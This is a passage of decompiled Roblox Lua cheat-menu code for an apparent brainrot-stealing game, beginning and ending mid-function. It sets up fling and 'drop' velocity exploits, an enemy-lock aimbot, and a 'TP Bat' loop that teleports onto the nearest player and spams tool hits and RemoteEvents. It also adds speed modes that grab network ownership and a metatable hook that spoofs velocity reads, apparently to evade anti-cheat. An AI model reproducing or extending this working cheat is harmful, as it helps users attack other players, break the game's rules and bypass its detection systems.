            v79 = nil
        end
        if v80 then
            pcall(task.cancel, v80)
            v80 = nil
        end
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if w2 then
            w2.AssemblyLinearVelocity = Vector3.zero
        end
        v82(false)
    end
    local v85 = function() -- [fn_2_118]
        v80 = nil
        v77 = false
        local w1 = v73.Character
        if w1 then
            local w2 = w1:FindFirstChild("HumanoidRootPart")
            local w3 = w1:FindFirstChildOfClass("Humanoid")
            if w2 then
                w2.AssemblyLinearVelocity = Vector3.zero
                w2.AssemblyAngularVelocity = Vector3.zero
                if w2.Position.Y < (-100) then
                    w2.CFrame = CFrame.new(w2.Position.X, 5, w2.Position.Z)
                end
                v83(w1, w2)
                if w3 and (w3.Health > 0) then
                    w3:ChangeState(Enum.HumanoidStateType.Running)
                end
            end
        end
        v82(false)
    end
    local v86 = function() -- [fn_2_119]
        if v77 then
            return
        end
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        local w3 = w1 and w1:FindFirstChildOfClass("Humanoid")
        if (not w2) or (not w3) then
            v82(false)
            return
        end
        if v76 == 1 then
            local w4 = w2.AssemblyLinearVelocity
            local w5 = Vector3.new(w4.X, 0, w4.Z).Magnitude
            local w6 = ((w5 > 5) and 0.6) or 0.25
            if (tick() - v78) < w6 then
                v82(false)
                return
            end
            v78 = tick()
            v77 = true
            v82(true)
            v80 = task.spawn(function() -- [fn_2_119_1]
                local x1 = tick()
                while v77 and ((tick() - x1) < 0.25) do
                    v72.Heartbeat:Wait()
                    local x2 = v73.Character
                    local x3 = x2 and x2:FindFirstChild("HumanoidRootPart")
                    if not x3 then
                        break
                    end
                    local x4 = x3.AssemblyLinearVelocity
                    x4 = Vector3.new(0, x4.Y, 0)
                    x3.AssemblyLinearVelocity = (x4 * 10000) + Vector3.new(0, 10000, 0)
                    v72.RenderStepped:Wait()
                    if x3 and x3.Parent then
                        x3.AssemblyLinearVelocity = x4
                    end
                    v72.Stepped:Wait()
                    if x3 and x3.Parent then
                        x3.AssemblyLinearVelocity = x4 + Vector3.new(0, 0.1, 0)
                    end
                end
                v85()
            end)
            task.delay(0.35, function() -- [fn_2_119_2]
                if v77 then
                    v85()
                end
            end)
            return
        end
        v77 = true
        v82(true)
        local w4 = tick()
        if v79 then
            v79:Disconnect()
        end
        v79 = v72.Heartbeat:Connect(function() -- [fn_2_119_3]
            local x1 = w1 and w1:FindFirstChild("HumanoidRootPart")
            if not x1 then
                if v79 then
                    v79:Disconnect()
                    v79 = nil
                end
                v77 = false
                v82(false)
                return
            end
            if (tick() - w4) >= v74 then
                if v79 then
                    v79:Disconnect()
                    v79 = nil
                end
                v83(w1, x1)
                x1.AssemblyLinearVelocity = Vector3.zero
                v77 = false
                v82(false)
                return
            end
            local x2 = x1.AssemblyLinearVelocity
            x1.AssemblyLinearVelocity = Vector3.new(x2.X, v75, x2.Z)
        end)
    end
    local v87 = Instance.new("Frame")
    v87.Name = "DropPanel"
    v87.Size = UDim2.new(1, 0, 0, 92)
    v87.BackgroundColor3 = v6
    v87.BorderSizePixel = 0
    v87.LayoutOrder = 3
    v87.Parent = v45
    local v88 = Instance.new("UICorner", v87)
    v88.CornerRadius = UDim.new(0, 10)
    local v89 = Instance.new("UIStroke", v87)
    v89.Color = v8
    v89.Thickness = 1.5
    local v90 = Instance.new("TextLabel")
    v90.BackgroundTransparency = 1
    v90.Position = UDim2.new(0, 8, 0, 4)
    v90.Size = UDim2.new(0, 100, 0, 16)
    v90.Text = "DROP"
    v90.Font = Enum.Font.GothamBold
    v90.TextSize = 11
    v90.TextColor3 = v12
    v90.TextXAlignment = Enum.TextXAlignment.Left
    v90.Parent = v87
    v52(v87, UDim2.new(0, 8, 0, 26), "Drop Brainrot", UDim2.new(0, 100, 0, 18))
    local v91, v92 = v51(v87, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_120]
        if b1 then
            task.spawn(v86)
        elseif v77 then
            v84()
        end
    end)
    v81 = v92
    v46.DropBR = {get = function() -- [fn_2_121]
        return v77
    end, set = function(b1) -- [fn_2_122]
        if b1 then
            task.spawn(v86)
        elseif v77 then
            v84()
        end
    end}
    v52(v87, UDim2.new(0, 8, 0, 58), "Mode", UDim2.new(0, 40, 0, 18))
    local v93 = v53(v87, UDim2.new(1, -92, 0, 58), UDim2.new(0, 42, 0, 18), "Fling", true)
    local v94 = v53(v87, UDim2.new(1, -46, 0, 58), UDim2.new(0, 38, 0, 18), "Jump", false)
    local v95 = function(b1, b2) -- [fn_2_123]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v96 = function(b1) -- [fn_2_124]
        if v77 then
            v84()
        end
        v76 = b1
        v95(v93, b1 == 1)
        v95(v94, b1 == 2)
    end
    v93.MouseButton1Click:Connect(function() -- [fn_2_125]
        v96(1)
    end)
    v94.MouseButton1Click:Connect(function() -- [fn_2_126]
        v96(2)
    end)
    v47.dropModeCtl = {get = function() -- [fn_2_127]
        return v76
    end, set = function(b1) -- [fn_2_128]
        v96(b1)
    end}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = 3
    local v74 = false
    local v75 = "TPBAT"
    local v76 = false
    local v77 = 0
    local v78 = function(b1) -- [fn_2_129]
        return v46[((b1 == "AIMBOT") and "BatAimbot") or "BatV2"]
    end
    local v79 = function() -- [fn_2_130]
        local w1 = v78(v75)
        if (not w1) or (not w1.set) then
            return
        end
        v77 = v77 + 1
        local w2 = v77
        local w3 = (w1.get and w1.get()) or false
        pcall(w1.set, true)
        task.delay(v73, function() -- [fn_2_130_1]
            if (w2 == v77) and (not w3) then
                pcall(w1.set, false)
            end
        end)
    end
    v72.Heartbeat:Connect(function() -- [fn_2_131]
        local w1 = v46.DropBR
        local w2 = (w1 and w1.get) and (w1.get() == true)
        if (v76 and (not w2)) and v74 then
            task.defer(v79)
        end
        v76 = w2
    end)
    local v80 = Instance.new("Frame")
    v80.Name = "AutoHitDropPanel"
    v80.Size = UDim2.new(1, 0, 0, 92)
    v80.BackgroundColor3 = v6
    v80.BorderSizePixel = 0
    v80.LayoutOrder = 4
    v80.Parent = v45
    Instance.new("UICorner", v80).CornerRadius = UDim.new(0, 10)
    local v81 = Instance.new("UIStroke", v80)
    v81.Color = v8
    v81.Thickness = 1.5
    local v82 = Instance.new("TextLabel")
    v82.BackgroundTransparency = 1
    v82.Position = UDim2.new(0, 8, 0, 4)
    v82.Size = UDim2.new(0, 140, 0, 16)
    v82.Text = "AUTO HIT AFTER DROP"
    v82.Font = Enum.Font.GothamBold
    v82.TextSize = 11
    v82.TextColor3 = v12
    v82.TextXAlignment = Enum.TextXAlignment.Left
    v82.Parent = v80
    v52(v80, UDim2.new(0, 8, 0, 26), "Auto Hit After Drop", UDim2.new(0, 150, 0, 18))
    local v83, v84 = v51(v80, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_132]
        v74 = b1
    end)
    v46.AutoHitAfterDrop = {get = function() -- [fn_2_133]
        return v74
    end, set = function(b1) -- [fn_2_134]
        v74 = b1 == true
        v84(v74)
    end}
    local v85 = v53(v80, UDim2.new(0, 8, 0, 58), UDim2.new(0.5, -12, 0, 24), "AIMBOT", false)
    local v86 = v53(v80, UDim2.new(0.5, 4, 0, 58), UDim2.new(0.5, -12, 0, 24), "TP BAT", true)
    local v87 = function(b1, b2) -- [fn_2_135]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v88 = function(b1) -- [fn_2_136]
        v75 = ((b1 == "AIMBOT") and "AIMBOT") or "TPBAT"
        v87(v85, v75 == "AIMBOT")
        v87(v86, v75 == "TPBAT")
    end
    v88(v75)
    v85.MouseButton1Click:Connect(function() -- [fn_2_137]
        v88("AIMBOT")
    end)
    v86.MouseButton1Click:Connect(function() -- [fn_2_138]
        v88("TPBAT")
    end)
    v47.afterDropMode = {get = function() -- [fn_2_139]
        return v75
    end, set = v88}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = false
    local v75 = 20
    local v76 = nil
    local v77 = function() -- [fn_2_140]
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if not w2 then
            return nil
        end
        local w3, w4 = nil, math.huge
        for w8, w9 in ipairs(v1:GetPlayers()) do
            if not ((w9 ~= v73) and w9.Character) then
                continue
            end
            local w10 = w9.Character:FindFirstChild("HumanoidRootPart")
            local w11 = w9.Character:FindFirstChildOfClass("Humanoid")
            if (w10 and w11) and (w11.Health > 0) then
                local w12 = (w10.Position - w2.Position).Magnitude
                if w12 < w4 then
                    w4 = w12
                    w3 = w10
                end
            end
        end
        return w3
    end
    local v78 = function() -- [fn_2_141]
        local w1 = v73.Character
        if not w1 then
            return
        end
        local w2 = w1:FindFirstChild("HumanoidRootPart")
        local w3 = w1:FindFirstChildOfClass("Humanoid")
        if (not w2) or (not w3) then
            return
        end
        local w4 = v77()
        if (not w4) or ((w4.Position - w2.Position).Magnitude > v75) then
            if not w3.AutoRotate then
                w3.AutoRotate = true
            end
            return
        end
        if w3.AutoRotate then
            w3.AutoRotate = false
        end
        local w5 = w4.AssemblyLinearVelocity
        local w6 = math.clamp(w5.Magnitude / 80, 0.08, 0.35)
        local w7 = w4.Position + (w5 * w6)
        local w8 = w4.Parent and w4.Parent:FindFirstChild("Head")
        local w9 = (w8 and w8.Position.Y) or w4.Position.Y
        local w10 = w2.Position.Y + (w3.HipHeight or 0)
        local w11 = math.clamp((w9 - w10) * 0.15, -1.5, 1.5)
        local w12 = Vector3.new(w7.X, w2.Position.Y + w11, w7.Z)
        if (w12 - w2.Position).Magnitude > 0.1 then
            local w13 = CFrame.lookAt(w2.Position, w12)
            local w14 = w2.CFrame:Inverse() * w13
            local w15, w16, w17 = w14:ToEulerAnglesXYZ()
            w16 = math.clamp(w16, -2.5, 2.5)
            w2.AssemblyAngularVelocity = w2.CFrame:VectorToWorldSpace(Vector3.new(0, w16 * 42, 0))
        end
    end
    local v79 = function() -- [fn_2_142]
        if v76 then
            v76:Disconnect()
        end
        local w1 = 0
        v76 = v72.Heartbeat:Connect(function(c1) -- [fn_2_142_1]
            if not v74 then
                return
            end
            w1 = w1 + c1
            if w1 < 0.033 then
                return
            end
            w1 = 0
            pcall(v78)
        end)
    end
    local v80 = function() -- [fn_2_143]
        if v76 then
            v76:Disconnect()
            v76 = nil
        end
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if w2 then
            w2.AssemblyAngularVelocity = Vector3.zero
            w2.AssemblyLinearVelocity = Vector3.new(w2.AssemblyLinearVelocity.X, -0.1, w2.AssemblyLinearVelocity.Z)
        end
        local w3 = w1 and w1:FindFirstChildOfClass("Humanoid")
        if w3 then
            w3.AutoRotate = true
        end
    end
    local v81 = Instance.new("Frame")
    v81.Name = "TargetingPanel"
    v81.Size = UDim2.new(1, 0, 0, 92)
    v81.BackgroundColor3 = v6
    v81.BorderSizePixel = 0
    v81.LayoutOrder = 5
    v81.Parent = v45
    local v82 = Instance.new("UICorner", v81)
    v82.CornerRadius = UDim.new(0, 10)
    local v83 = Instance.new("UIStroke", v81)
    v83.Color = v8
    v83.Thickness = 1.5
    local v84 = Instance.new("TextLabel")
    v84.BackgroundTransparency = 1
    v84.Position = UDim2.new(0, 8, 0, 4)
    v84.Size = UDim2.new(0, 100, 0, 16)
    v84.Text = "TARGETING"
    v84.Font = Enum.Font.GothamBold
    v84.TextSize = 11
    v84.TextColor3 = v12
    v84.TextXAlignment = Enum.TextXAlignment.Left
    v84.Parent = v81
    v52(v81, UDim2.new(0, 8, 0, 26), "Lock Enemy", UDim2.new(0, 100, 0, 18))
    local v85, v86 = v51(v81, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_144]
        v74 = b1
        if b1 then
            v79()
        else
            v80()
        end
    end)
    v46.LockEnemy = {get = function() -- [fn_2_145]
        return v74
    end, set = function(b1) -- [fn_2_146]
        v86(b1)
        v74 = b1
        if b1 then
            v79()
        else
            v80()
        end
    end}
    local v87 = v52(v81, UDim2.new(0, 8, 0, 58), "Lock Enemy Range", UDim2.new(0, 100, 0, 18))
    v87.TextSize = 9
    local v88 = Instance.new("TextBox")
    v88.Name = "LockRange"
    v88.Size = UDim2.new(0, 36, 0, 22)
    v88.Position = UDim2.new(1, -44, 0, 56)
    v88.BackgroundColor3 = v5
    v88.Text = tostring(v75)
    v88.Font = Enum.Font.GothamBold
    v88.TextSize = 12
    v88.TextColor3 = v10
    v88.TextXAlignment = Enum.TextXAlignment.Center
    v88.ClearTextOnFocus = false
    v88.Parent = v81
    local v89 = Instance.new("UICorner", v88)
    v89.CornerRadius = UDim.new(0, 6)
    local v90 = Instance.new("UIStroke", v88)
    v90.Color = v8
    v90.Thickness = 1.5
    v88:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_147]
        local w1 = v88.Text:gsub("%D", "")
        if v88.Text ~= w1 then
            v88.Text = w1
        end
    end)
    local v91 = function() -- [fn_2_148]
        local w1 = tonumber(v88.Text)
        if w1 then
            v75 = math.clamp(math.floor(w1), 5, 200)
        end
        v88.Text = tostring(v75)
    end
    v88.FocusLost:Connect(v91)
    v47.apply.LockRange = v91
    v45 = v44.MAIN
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = function(b1) -- [fn_2_149]
        return v22:FindFirstChild(b1, true)
    end
    local v75 = function(b1, b2) -- [fn_2_150]
        local w3 = v74(b1)
        local w4 = w3 and tonumber(w3.Text)
        return ((w4 and (w4 > 0)) and w4) or b2
    end
    local v76 = _G.__ApanVelocityHook or {hooked = false, roots = setmetatable({}, {__mode = "k"})}
    _G.__ApanVelocityHook = v76
    local v77 = nil
    local v78 = function(b1) -- [fn_2_151]
        if not b1 then
            return
        end
        v77 = b1
        v76.roots[b1] = true
        if v76.hooked then
            return
        end
        if (((type(getrawmetatable) ~= "function") or (type(setreadonly) ~= "function")) or (type(newcclosure) ~= "function")) or (type(checkcaller) ~= "function") then
            return
        end
        pcall(function() -- [fn_2_151_1]
            local x1 = getrawmetatable(b1)
            if not x1 then
                return
            end
            local x2 = rawget(x1, "__index")
            if (type(x2) ~= "function") and (type(x2) ~= "table") then
                return
            end
            local x3 = function(d1, d2) -- [fn_2_151_1_1]
                if type(x2) == "function" then
                    return x2(d1, d2)
                end
                return x2[d2]
            end
            setreadonly(x1, false)
            x1.__index = newcclosure(function(d1, d2) -- [fn_2_151_1_2]
                if ((not checkcaller()) and v76.roots[d1]) and ((d2 == "AssemblyLinearVelocity") or (d2 == "Velocity")) then
                    local y3 = x3(d1, d2)
                    if y3 and (y3.Magnitude > 20) then
                        return y3.Unit * 20
                    end
                    return y3
                end
                return x3(d1, d2)
            end)
            setreadonly(x1, true)
            v76.hooked = true
        end)
    end
    local v79 = function(b1) -- [fn_2_152]
        if not b1 then
            return
        end
        local w2 = b1:WaitForChild("HumanoidRootPart", 5)
        if w2 then
            v78(w2)
        end
    end
    task.spawn(v79, v73.Character)
    v73.CharacterAdded:Connect(function(b1) -- [fn_2_153]
        task.spawn(v79, b1)
    end)
    local v80 = "normal"
    local v81 = {}
    local v82 = false
    local v83 = function() -- [fn_2_154]
        if v80 == "lagger2" then
            return v75("LargerCarrySpeed", 80)
        end
        if v80 == "lagger1" then
            return v75("LargerNormalSpeed", 100)
        end
        if v80 == "carry" then
            return v75("CarrySpeed", 29)
        end
        return v75("NormalSpeed", 60)
    end
    local v84 = function(b1) -- [fn_2_155]
        if ((not b1) or (b1.Health <= 0)) or b1.PlatformStand then
            return true
        end
        local w2 = b1:GetState()
        if ((w2 == Enum.HumanoidStateType.Physics) or (w2 == Enum.HumanoidStateType.Ragdoll)) or (w2 == Enum.HumanoidStateType.FallingDown) then
            return true
        end
        for w6, w7 in ipairs({"AutoLeft", "AutoRight", "DropBR", "BatBypass", "BatAimbot"}) do
            local w8 = v46[w7]
            if not (w8 and w8.get()) then
                continue
            end
            return true
        end
        return v82
    end
    v72.RenderStepped:Connect(function() -- [fn_2_156]
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChildOfClass("Humanoid")
        local w3 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if (not w3) or v84(w2) then
            return
        end
        if v77 ~= w3 then
            v78(w3)
        end
        local w4 = v83()
        local w5 = w2.MoveDirection
        local w6 = w3.AssemblyLinearVelocity.Y
        if w5.Magnitude > 0.05 then
            pcall(function() -- [fn_2_156_1]
                w3:SetNetworkOwner(v73)
            end)
            local w7 = w5.Unit
            w3.AssemblyLinearVelocity = Vector3.new(w7.X * w4, w6, w7.Z * w4)
        else
            w3.AssemblyLinearVelocity = Vector3.new(0, w6, 0)
        end
    end)
    local v85 = function(b1) -- [fn_2_157]
        v80 = b1
        for w5, w6 in pairs(v81) do
            w6(v80 == w5)
        end
    end
    local v86 = 0
    local v87 = function() -- [fn_2_158]
        v86 = tick()
        pcall(function() -- [fn_2_158_1]
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChild("HumanoidRootPart")
            if not x2 then
                return
            end
            local x3, x4 = x2.CFrame:ToEulerAnglesYXZ()
            x2.CFrame = CFrame.new(x2.Position.X, -7, x2.Position.Z) * CFrame.Angles(0, x4, 0)
            x2.AssemblyLinearVelocity = Vector3.zero
            x2.AssemblyAngularVelocity = Vector3.zero
        end)
    end
    local v88 = {thread = nil, ragdollConn = nil, charConn = nil, hittingCooldown = false, autoBat = true, autoBatDelay = 0.08, cameraLock = true, range = 850, loopDelay = 0.018}
    local v89 = function() -- [fn_2_159]
        local w1 = v73.Character
        return w1 and w1:FindFirstChild("HumanoidRootPart")
    end
    local v90 = function() -- [fn_2_160]
        local w1 = v73.Character
        return w1 and w1:FindFirstChildOfClass("Humanoid")
    end
    local v91 = function() -- [fn_2_161]
        local w1 = v90()
        if not w1 then
            return
        end
        pcall(function() -- [fn_2_161_1]
            w1.PlatformStand = false
            w1.Sit = false
            w1.AutoRotate = true
            local x1 = w1:GetState()
            if (((x1 == Enum.HumanoidStateType.Physics) or (x1 == Enum.HumanoidStateType.Ragdoll)) or (x1 == Enum.HumanoidStateType.FallingDown)) or (x1 == Enum.HumanoidStateType.PlatformStanding) then
                w1:ChangeState(Enum.HumanoidStateType.GettingUp)
                w1:ChangeState(Enum.HumanoidStateType.Running)
            end
        end)
    end
    local v92 = function() -- [fn_2_162]
        local w1 = v90()
        if not w1 then
            return false
        end
        if w1.PlatformStand or w1.Sit then
            return true
        end
        local w2 = w1:GetState()
        return ((((w2 == Enum.HumanoidStateType.Physics) or (w2 == Enum.HumanoidStateType.Ragdoll)) or (w2 == Enum.HumanoidStateType.FallingDown)) or (w2 == Enum.HumanoidStateType.GettingUp)) or (w2 == Enum.HumanoidStateType.PlatformStanding)
    end
    local v93 = function(b1) -- [fn_2_163]
        if (not b1) or (not b1:IsA("Tool")) then
            return false
        end
        local w2 = string.lower(b1.Name)
        return (string.find(w2, "bat", 1, true) ~= nil) or (string.find(w2, "slap", 1, true) ~= nil)
    end
    local v94 = function() -- [fn_2_164]
        local w1 = v73.Character
        if not w1 then
            return nil
        end
        for w5, w6 in ipairs(w1:GetChildren()) do
            if not (v93(w6)) then
                continue
            end
            return w6
        end
        local w2 = v73:FindFirstChild("Backpack")
        if w2 then
            for w6, w7 in ipairs(w2:GetChildren()) do
                if not (v93(w7)) then
                    continue
                end
                pcall(function() -- [fn_2_164_1]
                    local x1 = w1:FindFirstChildOfClass("Humanoid")
                    if x1 then
                        x1:EquipTool(w7)
                    else
                        w7.Parent = w1
                    end
                end)
                return w7
            end
        end
        return w1:FindFirstChild("Bat")
    end
    local v95 = function(b1) -- [fn_2_165]
        v91()
        pcall(function() -- [fn_2_165_1]
            local x1 = v94()
            if not x1 then
                return
            end
            pcall(function() -- [fn_2_165_1_1]
                x1:Activate()
            end)
            if b1 and (typeof(firetouchinterest) == "function") then
                local x2 = x1:FindFirstChild("Handle")
                if x2 then
                    pcall(function() -- [fn_2_165_1_2]
                        firetouchinterest(x2, b1, 0)
                        firetouchinterest(x2, b1, 1)
                    end)
                    local x3 = b1.Parent and ((b1.Parent:FindFirstChild("UpperTorso") or b1.Parent:FindFirstChild("Torso")) or b1.Parent:FindFirstChild("Head"))
                    if x3 then
                        pcall(function() -- [fn_2_165_1_3]
                            firetouchinterest(x2, x3, 0)
                            firetouchinterest(x2, x3, 1)
                        end)
                    end
                end
            end
            for x5, x6 in ipairs(x1:GetDescendants()) do
                if not (x6:IsA("RemoteEvent")) then
                    continue
                end
                pcall(function() -- [fn_2_165_1_4]
                    x6:FireServer()
                end)
            end
        end)
    end
    local v96 = function(b1) -- [fn_2_166]
        v91()
        local w2 = v92()
        if v88.hittingCooldown and (not w2) then
            return
        end
        if not w2 then
            v88.hittingCooldown = true
        end
        v95(b1)
        if not w2 then
            task.delay(v88.autoBatDelay, function() -- [fn_2_166_1]
                v88.hittingCooldown = false
            end)
        end
    end
    local v97 = function() -- [fn_2_167]
        local w1 = v89()
        if not w1 then
            return nil
        end
        local w2, w3, w4 = nil, nil, v88.range
        for w8, w9 in ipairs(v1:GetPlayers()) do
            if not ((w9 ~= v73) and w9.Character) then
                continue
            end
            local w10 = w9.Character:FindFirstChildOfClass("Humanoid")
            local w11 = w9.Character:FindFirstChild("HumanoidRootPart")
            if (w10 and (w10.Health > 0)) and w11 then
                local w12 = (w11.Position - w1.Position).Magnitude
                if w12 < w4 then
                    local w13, w14, w15 = w12, w11, w9
                    w4 = w13
                    w2 = w14
                    w3 = w15
                end
            end
        end
        return w2, w3
    end
    local v98 = function(b1) -- [fn_2_168]
        if not v88.cameraLock then
            return
        end
        pcall(function() -- [fn_2_168_1]
            local x1 = workspace.CurrentCamera
            if x1 and (typeof(b1) == "Vector3") then
                x1.CFrame = CFrame.new(x1.CFrame.Position, b1)
            end
        end)
    end
    local v99 = function(b1) -- [fn_2_169]
        local w2 = v89()
        local w3 = v90()
        if (not w2) or (not b1) then
            return
        end
        pcall(function() -- [fn_2_169_1]
            if w2.SetNetworkOwner then
                w2:SetNetworkOwner(nil)
            end
        end)
        task.wait()
        local w4 = b1.Position + Vector3.new(0, 0.9, 0)
        w2.CFrame = CFrame.new(w4)
        w2.AssemblyLinearVelocity = b1.AssemblyLinearVelocity
        pcall(function() -- [fn_2_169_2]
            if w2.SetNetworkOwner then
                w2:SetNetworkOwner(v73)
            end
        end)
        if w3 then
            w3.PlatformStand = false
            w3.Sit = false
        end
        v98(b1.Position)
    end
    local v100 = function() -- [fn_2_170]
        if v88.thread then
            pcall(function() -- [fn_2_170_1]
                task.cancel(v88.thread)
            end)
            v88.thread = nil
        end
        if v88.ragdollConn then
            pcall(function() -- [fn_2_170_2]
                v88.ragdollConn:Disconnect()
            end)
            v88.ragdollConn = nil
        end
    end
    local v101 = function() -- [fn_2_171]
        v82 = false
        v100()
        if v88.charConn then
            pcall(function() -- [fn_2_171_1]
                v88.charConn:Disconnect()
            end)
            v88.charConn = nil
        end
        v88.hittingCooldown = false
    end
    local v102 = function() -- [fn_2_172]
        v100()
        v88.thread = task.spawn(function() -- [fn_2_172_1]
            while v82 do
                local x1 = v97()
                if x1 then
                    v91()
                    v99(x1)
                    if v88.autoBat then
                        v96(x1)
                    end
                end
                local x2 = v88.loopDelay
                if v92() then
                    x2 = 0.03
                end
                task.wait(x2)
            end
        end)
        v88.ragdollConn = v72.Heartbeat:Connect(function() -- [fn_2_172_2]
            if not v82 then
                return
            end
            if not v92() then
                return
            end
            v91()
            local x1 = v97()
            if x1 then
                v99(x1)
                if v88.autoBat then
                    v95(x1)
                end
            end
        end)
    end
    local v103 = function() -- [fn_2_173]
        v101()
        v82 = true
        v102()
        v88.charConn = v73.CharacterAdded:Connect(function() -- [fn_2_173_1]
            if not v82 then
                return
            end
            v100()
            task.wait(0.5)
            if v82 then
                v102()
            end
        end)
    end
    local v104 = function(b1, b2, b3, b4, b5) -- [fn_2_174]
        local w6 = Instance.new("Frame")
        w6.Name = b2
        w6.Size = UDim2.new(1, 0, 0, b4)
        w6.BackgroundColor3 = v6
        w6.BorderSizePixel = 0
        w6.LayoutOrder = b5
        w6.Parent = b1
        local w7 = Instance.new("UICorner", w6)
        w7.CornerRadius = UDim.new(0, 10)
        local w8 = Instance.new("UIStroke", w6)
        w8.Color = v8
        w8.Thickness = 1.5
        local w9 = Instance.new("TextLabel")
        w9.BackgroundTransparency = 1
        w9.Position = UDim2.new(0, 8, 0, 4)
        w9.Size = UDim2.new(0, 100, 0, 16)
        w9.Text = b3
        w9.Font = Enum.Font.GothamBold
        w9.TextSize = 11
        w9.TextColor3 = v12
        w9.TextXAlignment = Enum.TextXAlignment.Left
        w9.Parent = w6
        return w6
    end
    local v105 = v104(v44.MAIN, "ModesPanel", "MODES", 186, 5)
    local v106 = function(b1, b2, b3) -- [fn_2_175]
        v52(v105, UDim2.new(0, 8, 0, b1), b2, UDim2.new(0, 100, 0, 18))
        local w4, w5 = v51(v105, UDim2.new(1, -44, 0, b1), false, function(c1) -- [fn_2_175_1]
            v85((c1 and b3) or "normal")
        end)
        v81[b3] = w5
        v46[{carry = "Carry", lagger1 = "Lagger1", lagger2 = "Lagger2"}[b3]] = {get = function() -- [fn_2_175_2]
            return v80 == b3
        end, set = function(c1) -- [fn_2_175_3]
            v85((c1 and b3) or "normal")
        end}
    end
    v106(26, "Carry Speed", "carry")
    v106(58, "Lagger Normal", "lagger1")
    v106(90, "Lagger Carry", "lagger2")
    v52(v105, UDim2.new(0, 8, 0, 122), "TP Down", UDim2.new(0, 100, 0, 18))
    local v107, v108 = v51(v105, UDim2.new(1, -44, 0, 122), false, function(b1) -- [fn_2_176]
        if b1 then
            v87()
            task.delay(0.2, function() -- [fn_2_176_1]
                setTpDown(false)
            end)
        end
    end)
    v46.TpDown = {get = function() -- [fn_2_177]
        return (tick() - v86) < 0.2
    end, set = function(b1) -- [fn_2_178]
        if b1 then
            v108(true)
            v87()
            task.delay(0.2, function() -- [fn_2_178_1]
                v108(false)
            end)
        end
    end}
    local v109 = 20
    local v110 = 0.5
    local v111, v112, v113 = false, nil, 0
    local v114 = function(b1) -- [fn_2_179]
        if not b1 then
            return false
        end
        if (v73:GetAttribute("Stealing") == true) or (b1:GetAttribute("Stealing") == true) then
            return true
        end
        for w5, w6 in ipairs(b1:GetChildren()) do
            if not (w6:IsA("Tool")) then
                continue
            end
            local w7 = w6.Name:lower()
            if not ((w7:find("bat") or w7:find("slap")) or w7:find("medusa")) then
                return true
            end
        end
        return false
    end
    local v115 = function(b1) -- [fn_2_180]
        v111 = b1 == true
        if v112 then
            v112:Disconnect()
            v112 = nil
        end
        if not v111 then
            return
        end
        v112 = v72.Heartbeat:Connect(function() -- [fn_2_180_1]
            if (tick() - v113) < v110 then
                return
            end
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChild("HumanoidRootPart")
            if (not x2) or (not v114(x1)) then
                return
            end
            local x3 = RaycastParams.new()
            x3.FilterDescendantsInstances = {x1}
            x3.FilterType = Enum.RaycastFilterType.Exclude
            local x4 = workspace:Raycast(x2.Position, Vector3.new(0, -2000, 0), x3)
            if x4 and ((x2.Position.Y - x4.Position.Y) > v109) then
                v113 = tick()
                v87()
            end
        end)
    end
    v52(v105, UDim2.new(0, 8, 0, 154), "Auto TP Down", UDim2.new(0, 100, 0, 18))
    local v116, v117 = v51(v105, UDim2.new(1, -44, 0, 154), false, function(b1) -- [fn_2_181]
        v115(b1)
    end)
    v46.AutoTpDown = {get = function() -- [fn_2_182]
        return v111
    end, set = function(b1) -- [fn_2_183]
        v115(b1)
        v117(b1)
    end}
    local v118 = v104(v44.COMBAT, "TpBatPanel", "TP BAT", 92, 5)
    v52(v118, UDim2.new(0, 8, 0, 26), "TP Bat", UDim2.new(0, 100, 0, 18))
    local v119, v120 = v51(v118, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_184]
        if b1 then
            v103()
        else
            v101()
        end
    end)
    v52(v118, UDim2.new(0, 8, 0, 58), "TP Camera Lock", UDim2.new(0, 130, 0, 18))
    local v121, v122 = v51(v118, UDim2.new(1, -44, 0, 58), v88.cameraLock, function(b1) -- [fn_2_185]
        v88.cameraLock = b1
    end)
    v47.tpCamLock = {get = function() -- [fn_2_186]
        return v88.cameraLock
    end, set = function(b1) -- [fn_2_187]
        v88.cameraLock = b1 == true
        v122(v88.cameraLock)
    end}
    v46.BatV2 = {get = function() -- [fn_2_188]
        return v82
    end, set = function(b1) -- [fn_2_189]
        v120(b1)
        if b1 then
            v103()
        else
            v101()
        end
    end}
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = "ApanResetCam"
    local v75 = 0.4
    local v76 = 50000
    local v77 = true
    local v78 = 0.6
    local v79 = 6
    local v80 = false
    local v81 = function() -- [fn_2_190]
    
    end
    local v82 = function(b1) -- [fn_2_191]
        if b1:IsA("BasePart") or b1:IsA("Decal") then
            b1.LocalTransparencyModifier = 1
        end
    end
    local v83 = function() -- [fn_2_192]
        if v80 then
            return
        end
        local w1 = v73.Character
        if (not w1) or (not w1.Parent) then
            return
        end
        local w2 = w1:FindFirstChildOfClass("Humanoid")
        if (not w2) or (w2.Health <= 0) then
            return
        end
        local w3 = w2.RootPart or w1:FindFirstChild("HumanoidRootPart")
        v80 = true
        task.spawn(function() -- [fn_2_192_1]
            local x1 = workspace.CurrentCamera
